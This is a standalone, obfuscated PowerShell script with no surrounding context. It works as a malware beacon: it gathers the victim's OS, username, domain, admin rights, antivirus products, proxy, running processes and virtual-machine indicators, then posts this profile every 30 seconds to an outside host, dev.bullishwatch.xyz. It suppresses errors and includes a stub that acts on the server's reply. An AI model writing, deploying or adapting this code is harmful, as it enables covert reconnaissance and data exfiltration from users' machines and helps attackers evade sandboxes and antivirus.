$mid = '69c5d86d450b7313c9009051';
$FdnlNf = @("https://dev.bullishwatch.xyz/test")
$uVNGYW = [string]([int64]((Get-Date).ToUniversalTime() - (Get-Date -Date "1970-01-01T00:00:00Z")).TotalMilliseconds)
$isElevated = (New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$YOqDKJ = Get-CimInstance -ClassName Win32_OperatingSystem
$JIAOQM = Get-CimInstance Win32_ComputerSystem
while ($true) {
    try {
        $YfCSGq = $FdnlNf | Get-Random
        $clPveD = Get-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
        $fhsFgD = @("vmtoolsd","VBoxService","vmsrvc","vmusrvc","qemu-ga","xenservice","prl_tools","vboxtray")
        $AknNCS = Get-Process | Where-Object {$fhsFgD -contains $_.Name} | Select-Object -ExpandProperty Name
        $uAjEfP = $AknNCS.Count -gt 0
        $EiDwWH = (Get-Process | Select-Object -ExpandProperty Name) -join "|"
        $nobayw = "http://"+$clPveD.ProxyServer
        $swbAje = [string]::Join(',', $($(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntivirusProduct).displayName | Sort-Object -Unique))
        $profile = @{uid=$uVNGYW;mid=$mid;os=$YOqDKJ.Caption;build=$YOqDKJ.BuildNumber;user=$env:USERNAME;domain=$JIAOQM.Domain;admin=$isElevated;av=$swbAje;proxy=$nobayw;processes=$EiDwWH;vm=$uAjEfP} | ConvertTo-Json
        $response = Invoke-RestMethod -Uri $YfCSGq -Method POST -Body $profile -ContentType 'application/json'
        if (-not [string]::IsNullOrWhiteSpace($response)) {
            $ps = [PowerShell]::Create()
            $null = $ps.AddScript('Get-Date')
            $asyncResult = $ps.BeginInvoke()
        }
    } catch {}
    Start-Sleep -Seconds 30
}
